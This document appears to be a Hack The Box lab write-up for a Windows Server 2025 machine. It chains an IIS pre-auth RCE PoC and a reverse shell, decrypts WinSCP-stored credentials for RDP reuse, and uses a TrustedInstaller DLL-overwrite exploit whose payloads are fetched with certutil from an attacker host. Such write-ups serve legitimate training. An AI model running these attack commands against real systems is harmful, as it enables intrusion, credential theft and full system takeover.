---
title: "DarkTrust"
description: "A Windows Server 2025 Hack The Box machine chaining an IIS pre-auth RCE (CVE-2026-142748) to svc_web, WinSCP-stored credentials for an RDP pivot, and the TrustFall TrustedInstaller abuse (CVE-2026-88235) to SYSTEM."
date: 2026-12-19
platform: "Hack The Box"
os: "Windows"
difficulty: "Medium"
target: "10.129.237.14"
domain: "darktrust.htb"
executiveSummary: "DarkTrust was fully compromised from an unauthenticated foothold to SYSTEM. The front-facing ASP.NET/IIS site was vulnerable to the pre-authentication RCE CVE-2026-142748 (NemesIIS), granting code execution as the svc_web application-pool identity. A WinSCP configuration file on the host stored the session password for the user sarah, which was decrypted and reused over RDP. Finally, the TrustFall technique (CVE-2026-88235) abused the TrustedInstaller service via the CBS session COM object to overwrite a system DLL and spawn a SYSTEM-integrity shell, completing the compromise."
techniques: ["IIS pre-auth RCE", "CVE-2026-142748", "ASP.NET exploitation", "WinSCP credential extraction", "RDP", "TrustedInstaller abuse", "CVE-2026-88235", "DLL hijacking"]
tags: ["active-directory", "iis", "windows", "privilege-escalation", "rdp"]
cover: ../../assets/images/darktrust.png
coverAlt: "DarkTrust HTB"
chain:
  - "Foothold: IIS pre-auth RCE (CVE-2026-142748) → shell as svc_web"
  - "User: WinSCP.ini stored password → decrypt → RDP as sarah"
  - "Root: TrustFall / TrustedInstaller DLL overwrite (CVE-2026-88235) → SYSTEM"
---

## Initial Recon

### Nmap Scan

```bash
# Nmap 7.98 scan initiated Sat Dec 19 04:25:06 2026 as: /usr/lib/nmap/nmap -p- -Pn -sC -sV -A -vv -oN nmap_DarkTrust.txt 10.129.237.14
Nmap scan report for 10.129.237.14
Host is up, received user-set (0.074s latency).
Scanned at 2026-12-19 04:25:07 GMT for 155s
Not shown: 65533 filtered tcp ports (no-response)
PORT     STATE SERVICE       REASON          VERSION
443/tcp  open  ssl/https?    syn-ack ttl 127
| ssl-cert: Subject: commonName=DarkTrust
| Subject Alternative Name: DNS:DarkTrust
|_  http/1.1
3389/tcp open  ms-wbt-server syn-ack ttl 127 Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: DARKTRUST
|   NetBIOS_Computer_Name: DARKTRUST
|   DNS_Computer_Name: DarkTrust
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-18T20:27:34+00:00
Running (JUST GUESSING): Microsoft Windows 2022 (88%)
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

Two services are exposed: HTTPS (443) and RDP (3389). The TLS certificate and RDP NTLM info both name the host `DarkTrust`, and the product version `10.0.26100` identifies it as Windows Server 2025 / Windows 11 build 26100.

From the web service I was able to find the hostname:

```bash
┌──(penguin㉿0X0F)-[~]
└─$ cat /etc/hosts | grep darktrust.com
10.129.237.14 darktrust.com
```

We can add that to our local hosts file, then check the web stack the application is running on:

```bash
┌──(penguin㉿0X0F)-[~/OSCP/DarkTrust]
└─$ whatweb https://10.129.237.14/
https://10.129.237.14/ [200 OK] ASP_NET[4.0.30319], Country[RESERVED][ZZ], Email[inquiries@darktrust.com], HTML5, HTTPServer[Microsoft-IIS/10.0], IP[10.129.237.14], Microsoft-IIS[10.0], Title[DarkTrust Advisory], X-Powered-By[ASP.NET]
```

The site is `Microsoft-IIS/10.0` serving `ASP.NET 4.0.30319`, so we can try the recent IIS vulnerability **NemesIIS-CVE-2026-142748**.

## Foothold — Shell as svc_web

> Reference — https://github.com/dr34mhacks/NemesIIS-CVE-2026-142748-POC

Using the above PoC to get a reverse shell:

```bash
┌──(penguin㉿0X0F)-[~/OSCP/DarkTrust/NemesIIS-CVE-2026-142748-POC]
└─$ python3 nemesiis.py --host https://10.129.237.14 --shell

  ──────────────────────────────────────────────────────────────
  TARGET │ 10.129.237.14:443 │ https
  ──────────────────────────────────────────────────────────────

  [*] Testing 28 paths × 1 styles = 28 combinations
  [*] Mode: body │ WAF bypass: OFF

  ╔════════════════════════════════════════════════════════════╗
  ║  VULNERABLE!                                               ║
  ╠════════════════════════════════════════════════════════════╣
  ║  WinSxS: x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0...║
  ╚════════════════════════════════════════════════════════════╝

  ┌─ Output ───────────────────────────────────────────────────┐
  │ darktrust\svc_web                                          │
  └────────────────────────────────────────────────────────────┘
```

The PoC confirms code execution as `darktrust\svc_web`. The built-in interactive shell is a bit unstable, so a proper reverse shell is preferable. Checking privileges first:

```bash
  nemes@10> whoami /all
    USER INFORMATION
    ----------------
    User Name         SID
    ================= =============================================
    darktrust\svc_web S-1-5-21-1152179935-589108180-1989892463-1000

    PRIVILEGES INFORMATION
    ----------------------
    Privilege Name                Description                    State
    ============================= ============================== ========
    SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
    SeIncreaseWorkingSetPrivilege Increase a process working set Disabled
```

A low-privilege application-pool account. Catching a stable reverse shell with [penelope](https://github.com/brightio/penelope):

```bash
┌──(penguin㉿0X0F)-[~]
└─$ penelope -p 80
[+] Listening for reverse shells on 0.0.0.0:80
[+] [New Reverse Shell] => DARKTRUST 10.129.237.14 Microsoft_Windows_Server_2025_Datacenter-x64-based_PC 👤 darktrust\svc_web 😍️ Session ID <1>
[+] Interacting with session [1] • Readline • Menu key Ctrl-D ⇐
```

Grabbing the user flag:

```bash
PS C:\Users\svc_web\desktop> type user.txt
93e78416b012d9c247e21d577928d014
PS C:\Users\svc_web\desktop> whoami
darktrust\svc_web
```

## Lateral Movement — svc_web to sarah

From a `WinSCP.ini` configuration file on the host, we recover the stored session for the user **sarah**:

```ini
[Configuration]
JumpList=sarah@dc.darktrust.htb

[Sessions\sarah@dc.darktrust.htb]
HostName=dc.darktrust.htb
UserName=sarah
Password=A35C7F5C2F3D2E3D34383F72383D2E37282E292F287234283E3914061B25313F10370D32126B7DE3D1E8D8816AF182FABE53
```

The password is stored with WinSCP's reversible obfuscation. Download the file through the penelope session (`Ctrl + D`, then `download`):

```bash
(Penelope)─(Session [1])> download WinSCP.ini
[+] Downloaded '.../downloads/WinSCP.ini'
```

Then decrypt it with **WinSCPPasswdExtractor**:

```bash
pipx install WinSCPPasswdExtractor
```

```bash
┌──(penguin㉿0X0F)-[~/OSCP/DarkTrust/.../WinSCPPasswdExtractor]
└─$ WinSCPPasswdExtractor --path .../WinSCP.ini

[=======WinSCP.ini=======]
=====Sessions\sarah@dc.darktrust.htb=====
HostName: dc.darktrust.htb
UserName: sarah
Password: eHZGymcLkQnN7!
```

From the Nmap scan we know RDP (3389) is open, so we test the recovered credentials with NetExec:

```bash
┌──(penguin㉿0X0F)-[~/OSCP/DarkTrust/.../WinSCPPasswdExtractor]
└─$ nxc rdp 10.129.237.14 -u 'sarah' -p 'eHZGymcLkQnN7!'
RDP           10.129.237.14   3389   DARKTRUST        [*] Windows 11 / Server 2025 Build 26100 (name:DARKTRUST) (domain:DarkTrust) (nla:False)
RDP           10.129.237.14   3389   DARKTRUST        [+] DarkTrust\sarah:eHZGymcLkQnN7! (Pwn3d!)
```

## RDP as Sarah

```bash
xfreerdp3 /v:10.129.237.14 /u:sarah /p:'eHZGymcLkQnN7!' /cert:ignore
```

![Sarah RDP session](../../assets/images/darktrust-01.png)

Sarah is still a low-privilege user with no obvious escalation path:

![Sarah PowerShell privileges](../../assets/images/darktrust-02.png)

## Privilege Escalation — TrustFall to SYSTEM

To reach SYSTEM we use the recently released **TrustFall** technique (**CVE-2026-88235**). First, enumerate whether the `TrustedInstaller` service has full control over `System32`:

```bash
PS C:\Users\Public> icacls C:\WINDOWS\system32
C:\WINDOWS\system32 NT SERVICE\TrustedInstaller:(F)
                    NT SERVICE\TrustedInstaller:(CI)(IO)(F)
                    NT AUTHORITY\SYSTEM:(M)
                    BUILTIN\Administrators:(M)
                    BUILTIN\Users:(RX)
```

`TrustedInstaller` holds full control while our user does not. TrustFall triggers the TrustedInstaller service to perform a write on our behalf through the CBS session COM object. Using the public PoC:

> https://github.com/wa6n3r/CVE-2026-88235 — reference

From the existing shell, pull `payload.dll` and `TrustFall.exe` from a Python web server:

```bash
PS C:\USERs\Public> certutil -urlcache -f http://10.10.16.234:443/payload.dll payload.dll
****  Online  ****
CertUtil: -URLCache command completed successfully.
PS C:\USERs\Public> certutil -urlcache -f http://10.10.16.234:443/TrustFall.exe TrustFall.exe
****  Online  ****
CertUtil: -URLCache command completed successfully.
```

On the attacker machine, serve the files:

```bash
┌──(penguin㉿0X0F)-[~/Downloads/.../TrustFall]
└─$ python3 -m http.server 443
```

`TrustFall.exe` overwrites `phoneinfo.dll` with our payload through TrustedInstaller, spawning an interactive SYSTEM-integrity shell. With it we capture the root flag:

```bash
PS C:\Users\Public> .\TrustFall.exe run --force --payload payload.dll --shell
[*] payload: C:\Users\Public\payload.dll (amd64)
[*] target: C:\WINDOWS\system32\phoneinfo.dll
[*] deploying phoneinfo.dll through TrustedInstaller...
[+] planted: C:\WINDOWS\system32\phoneinfo.dll
[*] QueueReporting triggered (exit 0)
[*] waiting up to 60 s for the SYSTEM payload...
[+] SYSTEM payload connected. Type commands; 'exit' closes the shell.

Microsoft Windows [Version 10.0.26100.33296]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\System32> powershell
PS C:\Windows\System32> cd C:\Users\Administrator\Desktop
PS C:\Users\Administrator\Desktop> type root.txt
ee3417de3dbeb1354a93b0a0ff3a18a3
```

![SYSTEM shell and root flag](../../assets/images/darktrust-03.png)
